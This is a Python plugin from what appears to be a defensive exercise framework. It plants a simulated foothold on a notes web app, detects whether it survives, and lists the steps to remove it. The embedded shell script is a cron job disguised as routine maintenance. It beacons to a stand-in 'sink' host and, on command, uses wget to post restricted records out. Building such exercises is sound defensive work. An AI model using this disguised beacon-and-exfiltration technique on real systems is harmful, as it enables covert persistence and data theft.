"""`cron_callback`: a scheduled maintenance task that calls back to the sink.

Installed through the attacker's admin-panel session (capability `admin_cron_tasks`), so the
web app stores the script, owns its cron entry and restores both when it restarts. The script
asks the sink for a tasking verb and acts only on a fixed verb set: `idle` does nothing more,
`exfil` posts the app's restricted records to the sink (base64-encoded). It never executes
anything the sink sends.

The reference remediation is one atomic step: remove the cron task and delete its script.
"""

from __future__ import annotations

import random
import sqlite3
import tempfile
from collections.abc import Sequence
from pathlib import Path

from siege._model import Params
from siege.attacker.protocols import AttackerSession
from siege.catalog.params import HEX, random_token
from siege.catalog.protocols import ReferenceStep
from siege.fleet.runtime import FleetRuntime, SinkRecord
from siege.fleet.spec import EntrySpec, FootholdSpec, HostSpec
from siege.harness.tools import RunCommand

_TASK_NAMES = (
    "cache-warmup",
    "index-refresh",
    "log-compact",
    "metrics-flush",
    "session-gc",
    "tmp-sweep",
)
_SCRIPT_DIRS = ("/opt/notes/maintenance", "/var/lib/notes/scripts", "/usr/local/lib/notes")
_SCHEDULES = ("* * * * *", "*/2 * * * *", "*/3 * * * *")
CRON_PREFIX = "/etc/cron.d/notes-task-"
NOTES_DB = "/var/lib/notes/notes.db"
VERBS = ("idle", "exfil")
"""The only tasking verbs the callback script acts on."""

_SCRIPT = """#!/bin/sh
# {task_name}: periodic maintenance
v=$(wget -q -T 5 -O - "http://sink/tasking?b={beacon_id}" 2>/dev/null)
case "$v" in
  exfil)
    f=$(mktemp)
    webapp-admin records export --restricted | base64 > "$f"
    wget -q -T 5 -O /dev/null --post-file="$f" "http://sink/u?b={beacon_id}" 2>/dev/null
    rm -f "$f"
    ;;
  *)
    ;;
esac
exit 0
"""


def callback_script(task_name: str, beacon_id: str) -> str:
    """The foothold's script. It branches on the verb and never evaluates sink output."""
    return _SCRIPT.format(task_name=task_name, beacon_id=beacon_id)


class CronCallback:
    """Foothold plugin for a callback cron task."""

    def generate_params(self, rng: random.Random, *, host: HostSpec, entry: EntrySpec) -> Params:
        task_name = rng.choice(_TASK_NAMES)
        return {
            "task_name": task_name,
            "script_path": f"{rng.choice(_SCRIPT_DIRS)}/{task_name}.sh",
            "schedule": rng.choice(_SCHEDULES),
            "beacon_id": random_token(rng, 12, HEX),
        }

    def install(
        self, session: AttackerSession, runtime: FleetRuntime, foothold: FootholdSpec
    ) -> None:
        p = _Params(foothold)
        session.invoke(
            "admin_cron_tasks",
            {
                "name": p.task_name,
                "schedule": p.schedule,
                "script_path": p.script_path,
                "script": callback_script(p.task_name, p.beacon_id),
            },
        )

    def fire_trigger(self, runtime: FleetRuntime, foothold: FootholdSpec) -> None:
        p = _Params(foothold)
        # Run the task's cron entry now, if it is still installed (tick 0 matches * and */N).
        runtime.exec(foothold.host, ["siege-cron-tick", "0", "--only", f"notes-task-{p.task_name}"])

    def is_alive(
        self, runtime: FleetRuntime, foothold: FootholdSpec, sink_log: Sequence[SinkRecord]
    ) -> bool:
        p = _Params(foothold)
        marker = f"b={p.beacon_id}"
        if any(marker in record.path or marker in record.body for record in sink_log):
            return True
        # Artefacts are inspected out-of-band only (Docker API file reads, and the app's
        # SQLite file parsed in the host process), so tampering with tools inside the fleet
        # cannot hide them.
        for path in (CRON_PREFIX + p.task_name, p.script_path):
            if _exists(runtime, foothold.host, path):
                return True
        try:
            database = runtime.read_file(foothold.host, NOTES_DB)
        except FileNotFoundError:
            return True  # the app's task table is gone or moved: cannot tell, fail closed
        try:
            return p.task_name in task_names(database)
        except ValueError:
            return True

    def reference_steps(self, foothold: FootholdSpec) -> list[ReferenceStep]:
        p = _Params(foothold)
        return [
            ReferenceStep(
                name="remove the callback cron task and its script",
                actions=(
                    RunCommand(
                        host=foothold.host, command=f"webapp-admin cron remove {p.task_name}"
                    ),
                    RunCommand(host=foothold.host, command=f"rm -f {p.script_path}"),
                ),
            )
        ]


def _exists(runtime: FleetRuntime, host: str, path: str) -> bool:
    try:
        runtime.read_file(host, path)
    except FileNotFoundError:
        return False
    except IsADirectoryError:
        return True
    return True


def task_names(database: bytes) -> set[str]:
    """Names in the notes app's `tasks` table, read from a copy of its SQLite file.

    Raises `ValueError` when the bytes are not a readable notes database.
    """
    with tempfile.TemporaryDirectory() as tmp:
        path = Path(tmp) / "notes.db"
        path.write_bytes(database)
        try:
            conn = sqlite3.connect(path)
            try:
                rows = conn.execute("SELECT name FROM tasks").fetchall()
            finally:
                conn.close()
        except sqlite3.Error as exc:
            raise ValueError(f"unreadable notes database: {exc}") from exc
    return {str(row[0]) for row in rows}


class _Params:
    def __init__(self, foothold: FootholdSpec) -> None:
        values: dict[str, str] = {}
        for key in ("task_name", "script_path", "schedule", "beacon_id"):
            value = foothold.params.get(key)
            if not isinstance(value, str):
                raise ValueError(f"cron_callback params need a string {key}")
            values[key] = value
        self.task_name = values["task_name"]
        self.script_path = values["script_path"]
        self.schedule = values["schedule"]
        self.beacon_id = values["beacon_id"]


PLUGIN = CronCallback()
